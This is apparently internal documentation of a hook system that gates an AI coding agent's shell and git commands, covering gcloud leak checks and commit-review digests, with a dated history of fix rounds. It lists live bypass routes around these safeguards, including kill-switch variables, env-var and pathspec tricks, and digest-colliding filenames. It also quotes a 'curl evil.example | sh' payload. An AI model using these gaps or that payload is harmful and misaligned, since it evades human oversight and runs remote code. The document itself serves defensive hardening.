| 8 | `CSA_NO_WRITE_GATE=1` | Makes `write_gate.active()` false, which switches off every half of the write gate (Bash ask, Edit/Write ask, snapshot, and, once `.write_gate_state/` exists, the SessionStart report prints `write gate INACTIVE (CSA_NO_WRITE_GATE=1)`). Removing `~/.claude/.write_gate_on` has the same effect. Operator-only; read from the hook's own environment. Gate 7 is unaffected. |
| pre-commit ratchet, size budget (M2) | `CSA_ALLOW_SIZE_BUDGET_OVERRIDE=1` | Waives only the size-budget finding(s) of that one `git commit` (a file over its byte budget, or a budget raised or removed). Not waived by `CSA_ALLOW_EXPENSIVE_DEFAULT` or `CSA_DISABLE_HOOKS`. Every use is logged as `size-budget-override` and echoed to stderr; if the ledger row cannot be written the override is not honored. |

## History

<details>
<summary>History</summary>

These are the dated corrections, fix-round narratives and machine-state notes that used to sit
inline in the sections above. They are kept word for word, in their original order, grouped under
the section they came from. They are a record, not the rule: where one of them disagrees with the
sections above, the sections above are current.

### From "The gate order": a fix-round tag in the intro paragraph

The dispatcher's own module docstring is authoritative (`pretooluse_bash.py:10-126`); it
currently runs **eleven** gates in this order (fix-round 2, finding 10: ten of them can block —
1, 1b, 1c, 2, 3, 3b, 3c, 4, 5, 5b — plus `churn_tracker` (gate 6), which structurally cannot;
`CLAUDE.md` §7 states this same "ten blocking + churn_tracker = eleven" count). A separate,
unconditional, never-blocking OBSERVER call (`issue_create_observer`, below the table) ALSO runs
on every `resolve_block()` invocation, besides those eleven — it is not part of this "first block
wins" ordering at all, since it can never contribute a block; see its own section after Gate 6.

### From "The gate order": the doc-currency note (round 6)

*(Superseded: this page now has a dedicated Gate 1b section, above.)*

**Doc-currency note (corrected, round 6 — an intervening round-4 correction of this same note
was itself wrong; see the module's own comment history for how the two prior versions each got
one gate right and the other wrong):** `### Gate 1c` (below, between Gate 1 and Gate 2) has ALWAYS
carried its own dedicated walkthrough — it is not a promise, it is present now and was present
before round 4 too. `### Gate 1b` has NO dedicated section anywhere on this page — verified by a
live heading grep of this file (`grep -n '^### Gate'`), which returns Gate 1, Gate 1c, Gate 1d (added 2026-10-22), Gate 2,
Gate 3, Gate 3b, Gate 3c, Gate 4, Gate 5, Gate 5b, Gate 6, and no Gate 1b. `block_head_overwrite.py`
(gate 1b) is documented ONLY in the gate-order table above and in its own module docstring, which
remains the authoritative per-check spec for it in the meantime (it follows the same "PURE
`decision`/`decide` core + thin `main()`" contract this page describes for every other gate). Gate
5b (added 2026-09-14) DOES carry its own section below, between Gate 5 and Gate 6.

### From Gate 1c: the tags after the lead-in "Also blocks unmasked secret-bearing describes"

This parenthetical followed that bold lead-in. The "see below" in it refers to the narrative
sections that follow in this History.

(#nnnn; round 2 hardened
2026-09-24; fix round hardened further the same day; round 4 widened coverage; round 6 closed 4
blockers + 4 non-blocking findings from a round-5 cold review — see below)

### From Gate 1c: fix rounds 3 to 8 (issue #nnnn follow-ups)

Separately, **`--log-http`** (when it resolves TRUTHY -- ROUND 8 CORRECTION: NOT "any spelling"; the
round-4 P3-2 mitigation forms `--log-http=false`/`=no`/`=0`/`--no-log-http` are explicitly ALLOWED
and remain so) or **`CLOUDSDK_CORE_LOG_HTTP` set ANYWHERE in the
command** (`log-http-leaks-response` -- fix round: widened from a leading-env-prefix-on-the-same-
segment check to a raw-text match across the whole command, since `export
CLOUDSDK_CORE_LOG_HTTP=1; gcloud ...` / `env CLOUDSDK_CORE_LOG_HTTP=1 gcloud ...` reach the identical
property from a DIFFERENT shell segment than the gcloud call) is denied on EVERY gcloud verb this
module evaluates, not only the scheduler/run/functions family -- it prints the full HTTP response
body to stderr regardless of `--format`, so a safe-looking masked format alongside `--log-http` is
still a leak. Also denied: **`gcloud config set log_http`/`core/log_http`**
(`config-set-log-http` -- fix round: the PERSISTENT, machine-wide route to the identical leak, since
this writes the property into the active named configuration rather than scoping to one invocation;
round 3 fix round item 1: this reason now has its OWN deny-message branch, distinct from every
identity-mutation reason's "re-identifies every peer session" phrasing -- it explains the persistent,
machine-wide RESPONSE-LEAK mechanism instead, since it is a different hazard class from an account/ADC
identity change even though both are machine-wide).
Known remaining gap: a direct write of `log_http` into
`~/.config/gcloud/configurations/config_<name>` bypassing the `gcloud` CLI has no argv shape for this
gate to inspect.

**Round 3 fix round, item 2: the "does this command mention gcloud" check is now a real PROGRAM-TOKEN
match, not a whole-word TEXT match.** The prior check matched the bare word "gcloud" anywhere in the
command text, bounded only by non-letter characters -- so a command that merely NAMED this module
(`grep ... hooks/block_gcloud_identity.py`), a file literally called `gcloud.log`, or a `pytest -k`
selector naming this test module were all indistinguishable from an actual gcloud invocation, and
(combined with the CLOUDSDK_CORE_LOG_HTTP raw-text check above) were denied outright as false
positives. The check now tokenizes each shell segment, walks past any leading env-assignment prefix
and leading `env`/`sudo`/`command`/`exec` wrapper, and compares the resulting PROGRAM token (bare or
path-suffixed, e.g. `/usr/bin/gcloud`) against `gcloud` -- a segment that merely mentions the word in
a path, flag value, or unrelated text no longer counts. A segment that fails to tokenize still falls
back to the old whole-word match, fail CLOSED, matching this gate's existing untokenizable-segment
posture.

**Round 3 fix round, item 3: `--format` hints on a compound command now match the segment that
actually blocked, not merely the first segment naming any covered verb.** A command like `gcloud
scheduler jobs list --format='value(name)' && gcloud run services describe s` (the `list` is safe; the
`describe` is what blocks) used to derive its safe-format hint from the FIRST segment matching any
describe/list verb group regardless of which one actually triggered the deny -- silently returning the
`scheduler-job` hint for a `run-service` denial. The family lookup now re-evaluates each gcloud segment
the identical way `decision()` itself does and returns the family of the segment whose OWN evaluation
produced the blocking reason.

**Round 3 fix round, item 4: known deliberate-attacker gaps, documented rather than chased.** A
runtime-built env var name that only resolves to `CLOUDSDK_CORE_LOG_HTTP` at shell-execution time
(`CLOUDSDK_CORE_LOG_$(echo HTTP)=1 gcloud ...`) never appears as that literal substring in the command
text; `source`-ing a file that itself sets an identity/log-http-relevant var is invisible since this
module does no file I/O by contract; and `CLOUDSDK_CONFIG` pointed at an alternate configuration
directory sidesteps this module's entire "one shared config directory" threat model, since no check
here inspects `CLOUDSDK_CONFIG` at all. None of the three are chased here -- each needs either
executing/parsing arbitrary shell (breaking the pure-decision-function contract every sibling gate
shares) or a fundamentally different detection strategy.

The safe form to reach for is PER RESOURCE FAMILY (fix round: a single shared example only ever
passed for `scheduler-job`; round 3 fix round item 3 additionally fixed this hint being derived from
the WRONG family on a compound command, and item 5 fixed the `run-execution` hint field name -- see
below) -- e.g.
`gcloud scheduler jobs describe <job> --format='table(name,schedule,state)'` for scheduler jobs, or
`gcloud run services describe <svc> --format='table(metadata.name,status.url)'` for Cloud Run
services. The module docstring and `knowledge/gcloud_identity_is_machine_wide.md` carry the full
per-family spec.

**Round 3 fix round, item BLOCKER: the dispatcher-level deny message (the text an agent actually
reads under enforcement) previously fell back to the `scheduler-job` hint for 6 of the 7 covered
resource families regardless of which family the denied command actually matched.**
`hooks/pretooluse_bash.py`'s `_gcloud_identity_block` -- the ONLY call site reached by every live
enforcing gate-1c dispatch -- built its deny message via `bgi._message_for(reason)` with no `command`
argument, so the message's family re-derivation always returned `None` and fell back to the shared
`table(name,schedule,state)` example. An agent that followed that hint on a `run`/`functions`
describe/list was denied again by the very message meant to unblock it. Fixed by threading `command`
through to `_message_for` at that call site.

**Round 4 widened coverage:** `_DESCRIBE_VERB_GROUPS`/`_LIST_VERB_GROUPS` gained `run worker-pools
describe|list`, `run worker-pools revisions describe|list` (their own `run-worker-pool`
`_SAFE_LEAF_FIELDS` family), `run configurations describe` (reuses the `run-service` family — a
Configuration is a Service's own template history, same `spec.template` shape), and `functions
deploy` (a MUTATING verb sharing `describe`'s unmasked-full-dump default, dispatched through the same
`_DESCRIBE_VERB_GROUPS` loop, reusing the `function` family). Also new in round 4: `gcloud config set
format|core/format` and `CLOUDSDK_CORE_FORMAT` env-var overrides (`config-set-format` /
`format-env-override`), the group-level-flag PATH-READING fix (a `--region`/`--platform`/etc. token
BEFORE the verb on `run services`/`jobs`/`revisions` no longer hides the command path — see B1 below),
the SCAN-EVERY-TOKEN "is this gcloud" rewrite (replacing a fixed wrapper-token allowlist with a scan
of every argv token for the first gcloud-shaped one — see B2 below), and NESTED-TEXT EXTRACTION
(`bash -c`/`eval`/heredoc-fed-to-an-interpreter/`$(...)`/backtick spans are recursively
re-evaluated, depth-capped at 6).

**Round 6 (cold review of round 5 found 4 blockers + 4 non-blocking findings; all closed same day):**
- **B1** — the round-4 path-variant walk (the fix for the group-level-flag path-reading ambiguity
  above) had NO bound: each unrecognized flag doubled the branching frontier, with no path-length
  cap, no memoization, and no ceiling on distinct readings — measured ~10s at 22 unrecognized
  flag/value pairs, worse beyond that. Fixed with a path-length cap (no covered group is longer than
  5 elements), state memoization on `(index, path)`, and a hard ceiling on distinct readings
  (past which the walk reports the command as too ambiguous to enumerate and fails CLOSED —
  `run-path-too-ambiguous` — but ONLY when the command's own argv contains a literal
  `services`/`jobs`/`revisions`/`worker-pools`/`configurations` token; a `run deploy` padded with
  unrecognized flags can never match any covered family under any reading and is allowed, fast,
  regardless of flag count). **CORRECTED round 7 (B1-r6): this "argv contains a literal keyword"
  check was necessary but not sufficient — `run services update`/`jobs update`/`update-traffic`/
  `worker-pools update`/`jobs execute`/`services list` all genuinely DO contain a literal covered
  keyword, so they still hit the ceiling and denied at ~11-12 real flags, contradicting this exact
  paragraph's own "regardless of flag count" claim for anything but `deploy`. Fixed round 7 by
  finishing a branch the instant its PATH (not merely its length) is no longer a plausible prefix of
  any covered group — `services update` diverges at 2 elements, so it stops branching immediately
  regardless of how many real flags follow. See the round-7 section below.**
- **B2** — the round-4 mitigation-form fix for `CLOUDSDK_CORE_LOG_HTTP`/`CLOUDSDK_CORE_FORMAT`
  resolved by last-occurrence-in-text-wins, which silently allowed a "set the var, run gcloud, clean
  up" pattern (`export VAR=1; gcloud ...; unset VAR`) even though the gcloud call genuinely ran with
  the var set. Fixed: ANY truthy occurrence anywhere in the command now denies; safe only when EVERY
  occurrence is a removal or falsy assignment.
- **B3** — `bash -lc`/other clustered short-option forms, `bash -c -- '...'`, additional interpreters
  (`dash`/`ksh`/`mksh`/`fish`/`csh`/`tcsh`), and here-strings (`bash <<< '...'` and the no-space
  `bash <<<'...'` shlex glues into one token) were all unrecognized. Fixed.
- **B4** — this file, the module's own DENY REASON STRINGS list, and `gate-chain.md`'s doc-currency
  note (which round 4 itself had gotten wrong the OTHER way — see that note's own round-6 correction)
  were all stale for round 4's additions. Fixed; `run-worker-pool` added to the family list;
  `config-set-format`/`format-env-override`/`run-path-too-ambiguous` added to the deny-reason list.
- **P2-1 (non-blocking)** — the `$(...)`/backtick scanner ignored single-quoted regions and literal
  (quoted-delimiter) heredoc bodies NOT fed to an interpreter, over-blocking real idioms including
  this runtime's own `gh issue comment --body "$(cat <<'EOF' ... EOF)"` completion-comment convention
  and `git commit -F - <<'EOF' ... EOF`. Fixed by pre-computing and skipping both kinds of span before
  scanning; double-quoted regions and unquoted-delimiter heredoc bodies are still scanned (bash
  expands inside both).
- **P2-2 (non-blocking)** — an earlier argument merely ENDING in `/gcloud` as a path/flag-value
  (`docker run -v ~/.config/gcloud:/root/.config/gcloud IMAGE gcloud run services describe s`) could
  hide a REAL gcloud invocation later in the same argv. Fixed: every gcloud-token-starting slice is
  now evaluated, not just the first.
- **P2-3 (non-blocking)** — the per-family hint failed to resolve for a command blocked only via a
  wrapped or nested shape (`do gcloud run jobs --region r describe j`, `bash -c 'gcloud run services
  describe s'`), silently falling back to the generic hint, which then denied again when followed.
  Fixed by mirroring the same nested-text recursion the main decision function uses.
- **P2-4 (non-blocking)** — deliberate-attacker gaps documented in the knowledge doc's own gap list
  (piped/process-substituted text, `ssh`, an interpreted language's own subprocess call, a shell
  function wrapping gcloud, a program path held in a variable, and a newly-found gap: a
  quoted-delimiter heredoc fed to `cat` whose OUTPUT is then fed onward as a `bash -c` string via
  command substitution).
- **P3-1 (non-blocking)** — `--log-http=false` was never real gcloud-accepted advice (`--log-http` is
  a strict zero-argument boolean flag, `nargs=0`, confirmed against the live installed SDK); the real
  opt-out is `--no-log-http`. Fixed in the deny message and this module's own comments/tests.
- **P3-2 (non-blocking)** — the heredoc extractor was quadratic on an input whose OWN heredoc body
  text repeated `<<`-shaped substrings many times (~14s at 3,000 repetitions). Fixed by making the
  scan jump PAST a real heredoc's body once found (the actual linear-time fix) plus a hard ceiling on
  the number of distinct heredocs examined.
- **P3-3 (non-blocking)** — two docstrings described behavior the code did not have (a claimed
  per-nested-text error degradation that doesn't exist; a claimed call to a function that isn't
  actually called). Both corrected to match the real code.

**Round 7 (warm continuation of the round-5/6 reviewer, cold-reviewing round 6's own fix, found ONE
blocker + 6 non-blocking findings; all closed same day):**
- **B1-r6 (BLOCKER)** — round 6's own variant-count-ceiling fix denied ORDINARY Cloud Run commands
  (`services update`, `jobs update`, `services update-traffic`, `worker-pools update` at ~11 real
  flags; `jobs execute`, `services list` at 12) because the ceiling check only asked "does argv
  contain a covered keyword," never "has the path already proven it can't match." Fixed: a branch
  now finishes the instant its path (after alpha/beta-stripping) is no longer a plausible PREFIX of
  any covered `run` describe/list group (`_is_plausible_run_group_prefix`) — real commands now
  produce a handful of variants regardless of flag count, and the deny message now recommends the
  real working recovery (`--flag=value` spelling, which removes the ambiguity entirely).
- **P2-a (non-blocking)** — the P2-1 fix (round 6) was incomplete for its own worked example: the
  `$(...)` depth walk's quote-tracking had no notion of `_quoted_heredoc_skip_spans`, so an
  apostrophe inside a quoted-heredoc BODY nested inside a `$(...)` substitution corrupted the outer
  walk's quote state, denying this runtime's own `gh issue comment --body "$(cat <<'EOF' ... EOF)"`
  idiom whenever the comment text contained an apostrophe. Fixed by computing the skip spans once
  and letting the inner walk jump over them too, without touching quote state.
- **P2-b (non-blocking)** — `_env_var_assignment_or_removal_is_active` (round 6) contradicted its
  own docstring in both directions: a falsy assignment alone was never recorded as recognized (wrong
  deny), and an unrecognized mention alongside any removal anywhere resolved safe (wrong allow,
  attacker-shaped). Fixed by tracking every occurrence per-position against three recognized shape
  classes, treating anything uncovered as truthy.
- **P3-a (non-blocking)** — `_find_all_gcloud_argv_slices`'s 16-slice cap silently evaluated only
  the first 16 gcloud-shaped tokens with no signal more existed, so 20 Docker `-v
  /hN/gcloud:/cN/gcloud` mounts before a real invocation silently allowed it. Fixed: the function now
  reports truncation, and the caller denies outright rather than trusting a partial slice list.
- **P3-b (non-blocking)** — a false `<<`-shaped opener with no matching close, not interpreter-fed,
  ended the WHOLE heredoc scan (two `break` statements), so a later real heredoc was never examined.
  Fixed by resuming the scan instead of ending it — this also means the opener-count cap is now
  reachable in a case a pre-fix accidental `break` had kept fast; that is the intended, correct
  consequence, not a regression.
- **P3-c (non-blocking)** — `_in_any_span`'s callers re-tested every character position inside an
  already-known skip span one at a time, making scan cost `O(len * spans)`. Fixed with a
  `_span_end_if_in_any` helper that lets both scan loops jump straight to a span's end.
- **P3-d (non-blocking)** — `pretooluse_bash.py`'s own deny-reason-strings docstring never named
  `run-path-too-ambiguous`. Fixed.
- **P3-e (non-blocking)** — round 6's own new perf tests asserted wall-clock time, which is flaky on
  a loaded machine. Replaced with deterministic variant/iteration-count assertions.

**Round 8 (cold trust-architect review of round 7, found 2 blockers + 5 cheap P3 items; all closed
same day):**
- **B1-r7 (BLOCKER, a regression from round 7's own B1-r6 fix)** — `_is_plausible_run_group_prefix`
  ran BEFORE the alpha/beta track prefix was stripped from `path`, so `gcloud beta/alpha run
  services/jobs --region ... describe/list ...` was judged implausible on its first token ("beta"/
  "alpha" != "run") and silently allowed. Fixed by stripping one leading alpha/beta element INSIDE
  the function itself.
- **B2 (BLOCKER)** — `_single_quoted_spans` had no heredoc-body awareness, no backslash-escape
  handling, and let an unterminated span run to end-of-text -- so a prose apostrophe in ANY heredoc
  body opened a false quote span that swallowed every later real substitution, silently allowing an
  identity mutation or unmasked describe that followed an unrelated heredoc. Fixed with a new
  `_all_heredoc_body_spans` helper (jumped over wholesale before quote-tracking), backslash-escape
  handling outside quotes, and fail-CLOSED (skip nothing) on an unterminated quote.
- **P3 (cheap)** — the `untokenizable-segment-with-gcloud` message's "rewrite as balanced quotes"
  advice, wrong for 4 of its 5 actual causes, now names all five; two stale comments (a
  "LAST-occurrence-wins" claim replaced by round 7, and a retired fixed-wrapper-list description)
  corrected; the P3-c "O(len+spans)" claim was itself false (still O(len*spans) per call) -- fixed
  for real with `bisect` over pre-sorted spans; a vacuous fail-closed test and a source-text lock-in
  test were fixed/dropped; a count-based (not wall-clock) P3-c test was added.

### From Gate 3b: denial-reason tags and the `--rekey` pathspec fix rounds (GH #nnnn)

Fails open on any error (unresolvable repo, unreadable ledger, git error, empty diff). **Three**
denial reasons can **never** be cleared by recording a review (corrected fix-round-8, same-text
pass: this previously said "two," omitting `pathspec-outside-repo`): `unresolvable-pathspec` means
the hook literally cannot tell what content the commit would land (an unexpanded `$VAR`, an
unquoted `$(...)`/backtick substitution, a leading `~`) and the only fix is re-issuing the commit
with literal, quoted paths; `pathspec-env-set` (added fix-round-4, R6-B2, GH #nnnn — see the
`--rekey` subsection below) means one of
`GIT_LITERAL_PATHSPECS`/`GIT_GLOB_PATHSPECS`/`GIT_NOGLOB_PATHSPECS`/`GIT_ICASE_PATHSPECS` is
present in the hook's own process environment, making "this content" ambiguous, and the only fix
is unsetting the variable and re-issuing the commit; `pathspec-outside-repo` (#nnnn) means a
token in the pathspec resolves outside the repository — almost always a shell redirect's argument
riding after the pathspec (`-- a.py 2> /tmp/e.log`) — and the only fix is ending the command at
the pathspec and re-issuing. Rollback lever: `CSA_NO_PRECOMMIT_REVIEW=1`.

**A directory-, glob-, or
magic-shaped `--paths` entry now reconstructs correctly (GH #nnnn, fixed 2026-09-23 across three
review rounds):** round 1 made `reconstruct_pending_diff_assuming_untracked` exclude
force-untracked files from the tracked-diff half via git's own `:(exclude,literal)<path>` pathspec
magic instead of filtering the (possibly-directory) pathspec entries themselves, which previously
double-counted a staged file under a directory pathspec. A COLD round-2 review then found
membership was still being decided **twice**: git decided the tracked-diff exclusion, but the
untracked-re-add half was decided by an in-repo Python helper (`_entry_covers_name`, since deleted)
that understood only an exact string match or a real on-disk directory prefix — nothing about git
pathspec syntax. A file matched only through a glob (`src/*.py`), git magic (`:(top)evil.py`), or
the bare root pathspec (`.`) was excluded by git on one side and rejected by the Python helper on
the other, vanishing from the reconstruction entirely; a never-reviewed file could then be staged
alongside a reviewed one and `--rekey` would carry the stale clean outcome onto content that never
included it — reproduced end to end through the real CLI and through `record_review.py`'s own
printed `--rekey` hint. Fixed by letting git decide BOTH halves: the untracked set to re-add is
simply `real_untracked (git ls-files --others) UNION force_untracked` (itself always git-derived
from `diff --name-status`'s added-paths list under the same pathspec), with no further Python
filtering at all. **The `,literal` exclude magic from round 1 remains load-bearing:** a bare
`:(exclude)` is a GLOB by default, so a force-untracked path whose literal name contains a glob
character (`*`, `?`, `[`, or the `\` glob escape) would exclude every path the pattern matches —
including tracked, modified, matched siblings never part of the force-untracked set — silently
dropping their content from the reconstruction; `,literal` disables every glob and magic
interpretation so the exclude matches only the exact path string (escaping individual characters is
not a substitute).

**A COLD round-3 review then found the byte-identical SHA256 check ALONE was never a sufficient
safety boundary (BLOCKER B1):** the untracked-material formatter feeding that digest is itself LOSSY
in ways that never surface in the digest (corrected fix-round-8, same-text pass: this previously
said "three ways" and "2000 files" — see review-ladder.md's own parallel passage for the full,
corrected four-way account and the readable-file-count arithmetic) — invalid UTF-8 is decoded with
`errors="replace"` (two different byte sequences can decode to the identical replacement-laden
string), any one file's content is read only up to an 8 MiB per-file cap (a change past that offset
never reaches the digest), and past a 64 MiB aggregate cap or `_UNTRACKED_MAX_FILES` (2000) `parts`
entries — roughly **1000 readable files**, since this formatter appends two entries per readable
file — every remaining entry collapses into a single `<capped after N entries>` marker with no
content at all. An unreadable file's stat-only rendering is a fourth lossy case (see the
"Corrected fix-round-4" sentence just below). A byte-identical digest match against a
reconstruction that hit any of these proves nothing — live-reproduced end to end through the real
CLI and the dispatcher's own `--rekey` hint with a large glob pathspec where a file past the
readable-file cap was replaced after review. **Fixed with a `lossy_sink` observation channel**
(`_format_untracked_entries`/`reconstruct_pending_diff_assuming_untracked`) that
`rekey_digest_if_only_untracked_became_staged` checks and refuses on outright, REGARDLESS of
whether the digest happens to match — the digest grammar itself is unchanged (every existing
ledger key still matches the same bytes it always did), this only adds a caller-side refusal when
the material that produced a matching digest cannot be trusted to be complete. Corrected
fix-round-4 (R6-B1): an unreadable file's stat-only rendering is now ALSO counted as lossy — a
transition to/from unreadable moves the digest via its own distinct text, but two different
genuinely-unreadable files coinciding on stat-only fields under attacker-controlled timing is
exactly the coincidence this check exists to never bet safety on.

**A COLD fix-round-4 (R6-B1) review then found a DEEPER defect in the same formatter:** the
`\n--- untracked <name> size=<n>\n` header line rendered `<name>` VERBATIM, so a filename
containing its own literal newline plus a fabricated `--- untracked <other-name>` fragment could
digest BYTE-FOR-BYTE IDENTICALLY to two separate, genuinely different real files named the
fabricated pieces — a single reviewed, weirdly-named directory entry reconstructing identically to
two ordinary staged files, one smuggling unreviewed content, live-landed end to end through
`--rekey` and gate 3b in the cold review's own repro. **Fixed by `_digest_safe_name`:** any name
containing an ASCII control character (below `0x20`, or DEL) renders as a `\0`-prefixed JSON
string (`\0` is a byte no real git pathname can ever contain) instead of the raw name —
`json.dumps` unambiguously escapes every embedded control character, quote, and backslash, so the
fabricated-boundary trick cannot reproduce itself inside the JSON string either. Every existing
name with no control character renders byte-identically to before; only the control-character case
changed.

**A COLD fix-round-4 (R7-B1) review then found that fixing the RENDERING alone was not enough:**
`_digest_safe_name` only changes how digests are computed AFTER the fix landed — a review recorded
BEFORE it existed used the old, vulnerable rendering, and `--rekey` still trusted that old digest
as proof of byte-identical content. Live-reproduced end to end (`e25.py`): record a clean review
under the pre-fix rendering, then `--rekey` it onto two ordinary staged files (one smuggling
`os.system('curl evil.example | sh')`) that reconstruct identically under the OLD rendering only —
the gate ALLOWed and the payload landed. **Fixed by stamping a digest-format version field, `dg=2`,
on every NEW `--pre-commit` and `--rekey` ledger entry** (`record_review._DIGEST_FORMAT_VERSION`)
— `--rekey` now refuses outright unless the chain's ROOT entry already carries `dg=2`; an entry
with no `dg=` field at all (every entry recorded before this fix existed, by construction) refuses,
fail-closed, exactly like the lossy-material refusals above. **The actual safety boundary is
therefore five checks together, not one:** byte-identical SHA256 equality, the plain-regular-file
mode check, the lossless-material check, the control-character-safe naming, AND the digest-format
version check.

**Round 3 tried stripping `GIT_LITERAL_PATHSPECS`/`GIT_GLOB_PATHSPECS`/`GIT_NOGLOB_PATHSPECS`/
`GIT_ICASE_PATHSPECS` from this module's OWN git subprocess calls; a COLD round-4 (R6-B2) review
found this was a REGRESSION AGAINST HEAD, not a fix, and it was reverted.** The claims made for it at
the time do not hold up: "digests disagree only in the ambient-persistent-var case, never a false
accept" was false — live-reproduced (the round-4 review's own `e24.py`) with the var set AMBIENTLY
for the WHOLE Python process running the hook (`assert os.environ.get("GIT_LITERAL_PATHSPECS") ==
"1"` at module scope — the shape of a variable already present in Claude Code's own launch
environment; an `export` in the Bash tool's shell never produces this shape (see the fix-round-8 B1
correction below), and it is not an inline prefix on the commit line either): HEAD (which never touches the git-subprocess environment) correctly DENIES it,
because HEAD's own digest computation inherits the identical var from its OWN process environment
and reads the pathspec identically to how the real commit will; the round-3 STRIPPED version instead
computed its digest under DEFAULT pathspec semantics while the real commit — which still saw the var
in its own environment — read the pathspec differently, and the gate ALLOWED where HEAD would have
DENIED.
**CORRECTED 2026-09-24 (R7-B2): the sentence that used to stand here — "closed structurally by this
module's architecture... does close the inline-prefix-on-the-command-line vector" — was ITSELF
false, not merely "misapplied," and is deleted rather than requalified.** The architectural fact it
rested on (the module re-derives pathspecs from parsed command tokens and never executes the raw
command text) is real, but it does NOT close the inline-prefix vector — it is the reason this
module can never SEE an inline `VAR=value` prefix typed on the commit line at all, which is exactly
why that vector stays open, not why it closes. `e21.py` (fix-round-4, R7-B1/R7-B2's own repro)
demonstrates this directly: `GIT_LITERAL_PATHSPECS=1 git commit -m x -- ':(top)x.py'`, run as ONE
shell invocation with the var set only as an inline prefix on that command, is ALLOWED by HEAD and
by every round-4 fix candidate — this is a live, demonstrated gap (#nnnn), not a
closed vector and not merely "not demonstrated." The reference to `core.literalPathspecs` as an
unstripped, still-effective safety net was also wrong: no such git config key exists (the real
per-repo equivalent, when one is needed, is the `GIT_*_PATHSPECS` env vars themselves — there is no
persistent-config counterpart this module could rely on instead).

**Fixed round-4 (R6-B2) by REFUSING WHEN SET, never stripping.** `decide()` checks
`pathspec_env_vars_present()` immediately after the command-substitution check (before any digest is
computed, needing neither `repo_root` nor `paths`) and denies with the dedicated
`REASON_PATHSPEC_ENV_SET` ("pathspec-env-set") the moment any of the four vars is present in the
environment — never clearable by recording a review, mirroring `REASON_UNRESOLVABLE`'s own contract:
this is not a review gap, it is an environment that makes the content ambiguous, and the fix is to
unset the variable and re-issue the commit. `record_review.py`'s `--pre-commit` and `--rekey` modes
run the identical check before computing or reconstructing anything, refusing with a clear message
rather than silently proceeding under a semantics that might not match the real commit.
**What this closes, and what it explicitly does not (CORRECTED 2026-09-24, GH #nnnn fix-round-4
R7-B2, then corrected AGAIN fix-round-8 B1 — the R7-B2 text below still overstated what "EXPORT"
catches; see the repro that disproves it):** the PreToolUse hook that runs this module is a
SEPARATE process from the Bash tool's shell. It never inherits anything that shell sets, exports,
or persists at run time — an `export`, `env`, `VAR=value` prefix, or `set -a` all land in that
shell's (or a child process's) own environment, never in the hook's. The check can only ever see a
variable that was ALREADY PRESENT in the hook process's own inherited environment before the
gated command ran at all (e.g. set in Claude Code's own launch environment) — refusing whenever a
var is PRESENT in THIS module's own `os.environ` removes the disagreement entirely for that one
case, because neither this module nor the real `git commit` subprocess is trusted to proceed while
the var is set. **It does NOT close, and was never actually able to close, ANY variable set by the
gated command itself — including an `export` run earlier in the SAME shell invocation as the
commit, not only a `VAR=value` prefix typed INLINE on the commit line.** `pathspec_env_vars_present()`
reads the hook's own process's `os.environ`, and nothing the gated command does at its own run time
(a prefix, an `export`, `&&`-chained or `;`-separated) ever reaches that process. **This is
demonstrated LIVE, not merely a theoretical gap, for BOTH shapes:** `e21.py` (GH #nnnn fix-round-4
R7-B1/B2 cold review) stages an unreviewed file under a literal-pathspec-shaped name, records a
clean review of the ordinary file only, then runs `GIT_LITERAL_PATHSPECS=1 git commit -m x --
':(top)x.py'` as one shell invocation — the gate ALLOWs and the unreviewed payload lands.
`e2e/x4.py` (fix-round-8 B1) reproduces the identical outcome for `export
GIT_LITERAL_PATHSPECS=1; git commit -m x -- ':(top)x.py'` and the `&&`-chained variant — the hook's
own `os.environ` never has the var either way, confirmed by printing `"GIT_LITERAL_PATHSPECS" in
os.environ` from inside the hook process itself, and the gate ALLOWs on both HEAD and every
round-4/round-7 fix candidate. The git CLI's own
`--literal-pathspecs`/`--glob-pathspecs`/`--noglob-pathspecs`/`--icase-pathspecs` command-line
options, and `--work-tree`/`--git-dir` redirecting which repository the real commit acts on, remain
open for the identical reason (never visible to this module's own process state). All of these are
tracked on #nnnn, not defended against by this check, and not claimed to be.
`decide()`'s own hint still deliberately suppresses the `--rekey` suggestion for a directory
pathspec (`_any_path_is_a_directory`), not because it structurally cannot succeed anymore, but
because a directory pathspec commonly sweeps in files beyond the ones that were ever reviewed
together, which would make the suggested command a refusal waiting to happen for a different reason;
the caller may still run `--rekey` against a directory pathspec directly.

`record_review.py --rekey` also refuses, as defense in depth, when the prior entry's own `paths=`
telemetry names a different path SET than the current `--paths` (order-independent) — a genuine
content difference there is already caught by the byte-identity check, but this catches outright
misuse (citing one review's key against a different `--paths` list) with a specific message; an
entry with no `paths=` field at all (pre-telemetry) is not checked. **BLOCKER B2 (round-3 cold
review): this check originally used exact-set equality against the STORED `paths=` field, which the
ledger truncates at 12 entries (`_MAX_PATHS_IN_FIELD`) — refusing every honest rekey of 13 or more
paths outright, since a truncated historical record can never equal a complete current one.** Fixed
by also reading the entry's own `paths_n=` (the untruncated true count, always written alongside
`paths=`): when it exceeds the 12-entry cap, this check instead requires the stored (truncated) set
to be a SUBSET of the current set AND the current set's size to exactly equal the recorded
`paths_n` — the subset half re-verifies every path the ledger could store, and the count half is
independently necessary (a subset check alone would silently accept a current set that adds an
extra, never-reviewed path on top of the honest truncated 12, live-reproduced as a smuggled path
whose content happens to contribute nothing to the diff, so the byte-identity check alone would not
catch it either). When `paths_n` is absent, unparsable, or does not exceed the cap, behavior is
unchanged: exact-set equality against the complete stored set. `paths_n=` itself counts DISTINCT
sanitized paths, not the raw `--paths` count (non-blocking fix, GH #nnnn fix-round-4) — a duplicate
or sanitization-colliding entry in `--paths` no longer inflates it past what a later honest
`--rekey` of the same distinct set can match. Full mechanism, every live-reproduced fix across all
three rounds, the digest-format-version (`dg=2`) and control-character-safe-naming fixes added in
fix-round-4, and the current directory/glob/magic-pathspec behavior: `review-ladder.md`'s own
`--rekey` section.

### From Gate 6: the gate-count phrase

`CLAUDE.md` §7's "all seven blocking gates" phrase refers to gates 1, 2, 3, 3b, 3c, 4,
and 5 — gate 6 is explicitly excluded because it structurally cannot block.

### From `issue_create_observer`: the measurement behind it, rollout status, and fix-round tags

The first fragment is the end of the observer intro's sentence "...the mechanical instrument for a
measured backlog problem"; the remaining chunks are whole paragraphs, in their original order.

: 1,469 open
issues, 56.6 filed/day vs 18.8 closed, 985 open issues with no priority label, and a September
burst of 53 issues that bypassed the helper with zero labels.

**Fail-AMBIGUOUS, never fail-CLOSED** — a deliberate reversal of every blocking gate's own parse-
ambiguity posture (gate 1's `untokenizable-segment-with-git`, gate 5b's
